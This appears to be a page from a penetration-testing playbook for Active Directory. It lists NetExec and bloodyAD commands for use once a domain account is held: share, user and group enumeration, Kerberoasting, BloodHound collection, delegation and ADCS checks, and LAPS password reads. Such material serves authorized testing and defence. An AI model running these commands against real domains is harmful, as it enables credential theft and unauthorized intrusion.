# Username and Password


Use this phase after you have a valid domain account. Start with read-only enumeration, then test the permissions the account actually has.

## Validate and Enumerate

```bash
nxc smb <DC_IP> -u '<USERNAME>' -p '<PASSWORD>'
nxc smb <DC_IP> -u '<USERNAME>' -p '<PASSWORD>' --shares --users --groups
nxc ldap <DC_IP> -u '<USERNAME>' -p '<PASSWORD>' --users --groups
```

## Kerberoasting

```bash
nxc ldap <DC_IP> -u '<USERNAME>' -p '<PASSWORD>' \
  --kerberoasting <KERBEROAST_OUTPUT>
```

See [Kerberoasting](../initial-attacks/kerberoasting.md), including [targetedKerberoast](../initial-attacks/kerberoasting.md#targeted-kerberoasting) for users without an existing SPN.

## BloodHound

```bash
nxc ldap <DC_IP> -u '<USERNAME>' -p '<PASSWORD>' --bloodhound \
  --dns-server <DNS_IP> --dns-tcp -c All
```

## Permissions and ACLs

```bash
nxc ldap <DC_IP> -u '<USERNAME>' -p '<PASSWORD>' --find-delegation
nxc ldap <DC_IP> -u '<USERNAME>' -p '<PASSWORD>' -M adcs
nxc smb <DC_IP> -u '<USERNAME>' -p '<PASSWORD>' --laps
```

```bash
bloodyAD --host <DC_IP> -d '<DOMAIN>' -u '<USERNAME>' -p '<PASSWORD>' \
  get writable --detail
```
